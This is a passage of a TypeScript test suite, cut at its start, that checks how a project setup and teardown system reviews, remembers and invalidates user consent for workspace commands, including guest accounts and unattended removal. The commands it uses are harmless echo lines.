        const { root, input } = await fixture(manifest, { 'web.cjs': 'console.log("web");', 'manual.cjs': 'console.log("manual");' });
        const setup = await reviewed(input);
        expect((await reviewed({ ...input, purpose: 'teardown' })).reviewedEffectDigest).toBe(setup.reviewedEffectDigest);
        await writeFile(join(root, 'manual.cjs'), 'console.log("manual changed");');
        await writeFile(join(root, '.happier/project.json'), JSON.stringify({ ...manifest,
            services: { ...manifest.services, web: { ...manifest.services.web, runtime: { ...manifest.services.web.runtime, portSlot: 1, title: 'Browser' } } },
        }));
        expect((await reviewed(input)).reviewedEffectDigest).toBe(setup.reviewedEffectDigest);
        await writeFile(join(root, 'web.cjs'), 'console.log("web changed");');
        const changed = await reviewed(input);
        expect(changed.reviewedEffectDigest).not.toBe(setup.reviewedEffectDigest);
        await writeFile(join(root, '.happier/project.json'), JSON.stringify({ ...manifest,
            services: { ...manifest.services, web: { ...manifest.services.web, runtime: { ...manifest.services.web.runtime, autostart: false } } },
        }));
        expect((await reviewed(input)).reviewedEffectDigest).not.toBe(changed.reviewedEffectDigest);
    });

    it('shares remembered consent across setup and teardown while retaining phase-specific execution', async () => {
        const { input } = await fixture({ version: 1, workspace: {
            setup: [{ kind: 'command', command: 'echo setup' }],
            teardown: [{ kind: 'command', command: 'echo teardown' }],
        } });
        const setup = await reviewed(input);
        const teardown = await reviewed({ ...input, purpose: 'teardown' });
        expect(teardown.reviewedEffectDigest).toBe(setup.reviewedEffectDigest);
        expect(setup.reviewedEffect.lifecycle).toMatchObject({ setup: [{ command: 'echo setup' }], teardown: [{ command: 'echo teardown' }] });
        expect(setup.commands).toMatchObject([{ source: { command: 'echo setup' } }]);
        expect(teardown.commands).toMatchObject([{ source: { command: 'echo teardown' } }]);
        trustTransport(setup.reviewedEffectDigest);
        expect(await prepareProjectSetup({ ...input, purpose: 'teardown' })).toMatchObject({ kind: 'prepared', consent: 'trusted' });
    });

    it('reviews teardown-only lifecycle consent during setup and reuses its remembered digest at teardown', async () => {
        const { root, input } = await fixture({ version: 1, workspace: {
            teardown: [{ kind: 'command', command: 'echo cleanup' }],
        } });
        const setupInput = { ...input, successHomeDir: root };
        const plan = await reviewed(setupInput);
        expect(plan.commands).toEqual([]);
        trustTransport(null);
        expect(await inspectProjectSetup(setupInput, { reviewConsent: true })).toMatchObject({
            setupReadiness: { kind: 'unprepared', reviewedEffectDigest: plan.reviewedEffectDigest },
            setupReview: { reviewedEffectDigest: plan.reviewedEffectDigest,
                reviewedEffect: { lifecycle: { teardown: [{ command: 'echo cleanup' }] } } },
            setupConsent: { kind: 'required', code: 'project_setup_consent_required' },
        });
        expect(await prepareProjectSetup(setupInput)).toMatchObject({ kind: 'pendingApproval', code: 'project_setup_consent_required' });
        trustTransport(plan.reviewedEffectDigest);
        expect(await prepareProjectSetup(setupInput)).toMatchObject({ kind: 'prepared', consent: 'trusted', plan: { commands: [] } });
        expect(await prepareProjectSetup({ ...setupInput, purpose: 'teardown' })).toMatchObject({
            kind: 'prepared', consent: 'trusted', plan: { reviewedEffectDigest: plan.reviewedEffectDigest,
                commands: [{ source: { command: 'echo cleanup' } }] },
        });
        const noCleanup = await fixture({ version: 1, workspace: { setup: [{ kind: 'command', command: 'echo setup' }] } });
        expect(await prepareProjectSetup({ ...noCleanup.input, purpose: 'teardown' })).toMatchObject({ kind: 'notRequired' });
    });

    it('invalidates lifecycle consent when the other phase executable changes', async () => {
        const manifest = { version: 1, workspace: {
            setup: [{ kind: 'command', command: 'echo setup' }],
            teardown: [{ kind: 'command', command: 'sh cleanup.sh' }],
        } };
        const { root, input } = await fixture(manifest, { 'cleanup.sh': 'echo first' });
        const before = await reviewed(input);
        await writeFile(join(root, 'cleanup.sh'), 'echo changed');
        expect((await reviewed(input)).reviewedEffectDigest).not.toBe(before.reviewedEffectDigest);
    });

    it('refuses Project setup when the admitted requester has no Settings, even with a fallback policy', async () => {
        const { input } = await fixture({ version: 1, workspace: { setup: [{ kind: 'command', command: 'echo setup' }] } });
        const plan = await reviewed(input);
        const child = await createDeploymentChildRequesterHarness({ switchedRoot: true });
        const channel = await createRequesterCurrentnessSocketHarness();
        let prepared: Awaited<ReturnType<typeof child.prepare>> | undefined;
        try {
            vi.spyOn(axios, 'get').mockImplementation(async url => {
                if (url.endsWith('/v1/account/profile')) return { status: 200, data: { id: 'bob' } };
                if (url.endsWith('/v1/account/encryption/currentness')) return { status: 200, data: child.currentness };
                throw new Error('Unexpected requester Home read');
            });
            prepared = await child.prepare();
            expect(readRequesterAccountActionContext(prepared.authorization)?.accountSettingsContext).toBeNull();
            const request = {
                ...input,
                requester: { authorization: prepared.authorization, effectActionId: 'projects.prepare', serverHttpBaseUrl: child.serverHttpBaseUrl },
                approvalContext: { surface: 'agent' as const },
                secretEnvironment: withSavedSecretMaterializer({
                    accountSettings: { actionsSettingsV1: normalizeActionsSettingsV1({
                        v: 1, approvalWaivedSurfaces: { 'projects.prepare': ['agent'] },
                    }) },
                    settingsSecretsReadKeys: [],
                }),
            };
            await expect(admitReviewedProjectSetup(request, plan)).resolves.toEqual({
                kind: 'refused', code: 'requester_account_material_unavailable',
            });
        } finally {
            await prepared?.dispose();
            await channel.close();
        }
    });

    it('requires remembered lifecycle consent for unattended removal even when setup invocation approval is waived', async () => {
        const { input } = await fixture({ version: 1, workspace: { teardown: [{ kind: 'command', command: 'echo cleanup' }] } });
        trustTransport(null);
        const unattended = { ...input, purpose: 'teardown' as const, requireRememberedConsent: true as const,
            approvalContext: { authority: 'account_automation' as const, surface: 'agent' as const,
                actionsSettings: normalizeActionsSettingsV1({ v: 1, actions: {}, approvalWaivedSurfaces: { 'projects.prepare': ['agent'] } }) } };
        expect(await prepareProjectSetup(unattended)).toMatchObject({ kind: 'pendingApproval', code: 'project_setup_consent_required' });
        const plan = await reviewed(unattended);
        trustTransport(plan.reviewedEffectDigest);
        expect(await prepareProjectSetup(unattended)).toMatchObject({ kind: 'prepared', consent: 'trusted' });
    });

    it("follows an encrypted guest's own answer about setup steps on another person's computer", async () => {
        const { input } = await fixture({ version: 1, workspace: { setup: [{ kind: 'command', command: 'echo setup' }] } });
        const guest = (accountId: string) => {
            const facts = { accountId, serverId: 'home', accountEncryptionMode: 'e2ee' as const, isCurrent: async () => true };
            const rows = { workspaceRefs: [input.workspace] };
            const authorization = { ...ExternalActionExecutionAuthorizationV1Schema.parse({ v: 1, token: 'guest-root', binding: { accountId,
                authentication: { kind: 'account', tokenEpoch: 1 }, serverIdentityId: 'home-identity', machineId: 'machine-a', custodianAccountId: 'owner',
                installationId: 'installation', actionId: 'projects.prepare', requestId: 'guest-setup', requestEnvelopeDigest: 'a'.repeat(43),
                target: { kind: 'machine', machineId: 'machine-a' }, accountEncryptionMode: 'e2ee' } }),
                requesterAccountProjection: { ...facts, projectRequestRows: { sent: rows, current: rows.workspaceRefs }, readArtifact: async () => null,
                    projectAccountRowCipher: { open: () => { throw new Error('closed on this computer'); } } },
                requesterHttpProjection: { ...facts, serverIdentityId: 'home-identity', serverHttpBaseUrl: 'https://requester.example',
                    createRequestHeaders: async () => ({}) } } satisfies ExternalActionExecutionAuthorizationV1;
            // The settings beside the call are the computer owner's, who isn't asked about anything.
            return { ...input, requester: { authorization, effectActionId: 'projects.prepare' as const, serverHttpBaseUrl: 'https://requester.example' },
                approvalContext: { surface: 'agent' as const, actionsSettings: normalizeActionsSettingsV1({
                    v: 1, actions: {}, approvalWaivedSurfaces: { 'projects.prepare': ['agent'] } }) } };
        };
        const choose = (accountId: string, settingsVersion: number, settings: unknown) => rememberRequesterActionChoices(accountId, {
            settingsVersion, settings: normalizeActionsSettingsV1(settings) });
        const asks = { kind: 'pendingApproval', code: 'project_setup_consent_required' };

        // Nothing of theirs is known here yet, or they kept the usual question.
        expect(await prepareProjectSetup(guest('guest-setup-choices'))).toMatchObject(asks);
        choose('guest-setup-choices', 1, { v: 1, actions: {} });
        expect(await prepareProjectSetup(guest('guest-setup-choices'))).toMatchObject(asks);

        choose('guest-setup-choices', 2, { v: 1, actions: {}, approvalWaivedSurfaces: { 'projects.prepare': ['agent'] } });
        expect(await prepareProjectSetup(guest('guest-setup-choices'))).toMatchObject({ kind: 'prepared', consent: 'thisTime' });
        expect(await prepareProjectSetup({ ...guest('guest-setup-choices'), requireRememberedConsent: true })).toMatchObject(asks);
        expect(await prepareProjectSetup(guest('another-guest-setup-choices'))).toMatchObject(asks);

        choose('guest-setup-choices', 3, { v: 1, actions: { 'projects.prepare': { approvalRequiredSurfaces: ['agent'] } } });
        expect(await prepareProjectSetup(guest('guest-setup-choices'))).toMatchObject(asks);
    });

    it('binds an explicit cleanup skip to the current reviewed teardown effect before honoring it', async () => {
        const { root, input } = await fixture({ version: 1, workspace: { teardown: [{ kind: 'command', command: 'sh cleanup.sh' }] } },
            { 'cleanup.sh': 'echo reviewed' });
        trustTransport(null);
        const teardown = { ...input, purpose: 'teardown' as const };
        const original = await reviewed(teardown);
        expect(await prepareProjectSetup({ ...teardown, expectedEffectDigest: original.reviewedEffectDigest, skipForInvocation: true }))
            .toMatchObject({ kind: 'skippedForInvocation' });
        await writeFile(join(root, 'cleanup.sh'), 'echo edited');
        const changed = await reviewed(teardown);
        expect(changed.reviewedEffectDigest).not.toBe(original.reviewedEffectDigest);
        expect(await prepareProjectSetup({ ...teardown, expectedEffectDigest: original.reviewedEffectDigest, skipForInvocation: true }))
            .toMatchObject({ kind: 'pendingApproval', code: 'project_setup_effect_changed',
                plan: { reviewedEffectDigest: changed.reviewedEffectDigest, reviewedEffect: changed.reviewedEffect } });
    });

    it('shares reviewed lifecycle consent with teardown and distinguishes empty/platform-inapplicable preparation', async () => {
        const { input } = await fixture({ version: 1, workspace: {
            setup: [{ kind: 'command', command: 'echo setup' }], teardown: [{ kind: 'command', command: 'echo teardown' }],
        } });
        const setup = await reviewed(input);
        const teardownInput = { ...input, purpose: 'teardown' as const };
        const teardown = await reviewed(teardownInput);
        expect(teardown.reviewedEffectDigest).toBe(setup.reviewedEffectDigest);
        expect(teardown.executionEnvironmentEffectDigest).toBe(setup.executionEnvironmentEffectDigest);
        trustTransport(setup.reviewedEffectDigest);
        expect(await prepareProjectSetup(teardownInput)).toMatchObject({ kind: 'prepared', consent: 'trusted',
            plan: { commands: teardown.commands } });
        expect(teardown.commands).not.toEqual(setup.commands);
        const inapplicable = await fixture({ version: 1, workspace: { setup: [{ kind: 'command', command: 'echo Windows setup', platforms: ['windows'] }] } });
        expect(await prepareProjectSetup(inapplicable.input)).toMatchObject({ kind: 'notRequired', plan: { commands: [] } });
        const absent = await fixture({ version: 1 });
        expect(await prepareProjectSetup(absent.input)).toMatchObject({ kind: 'notRequired' });
    });
});
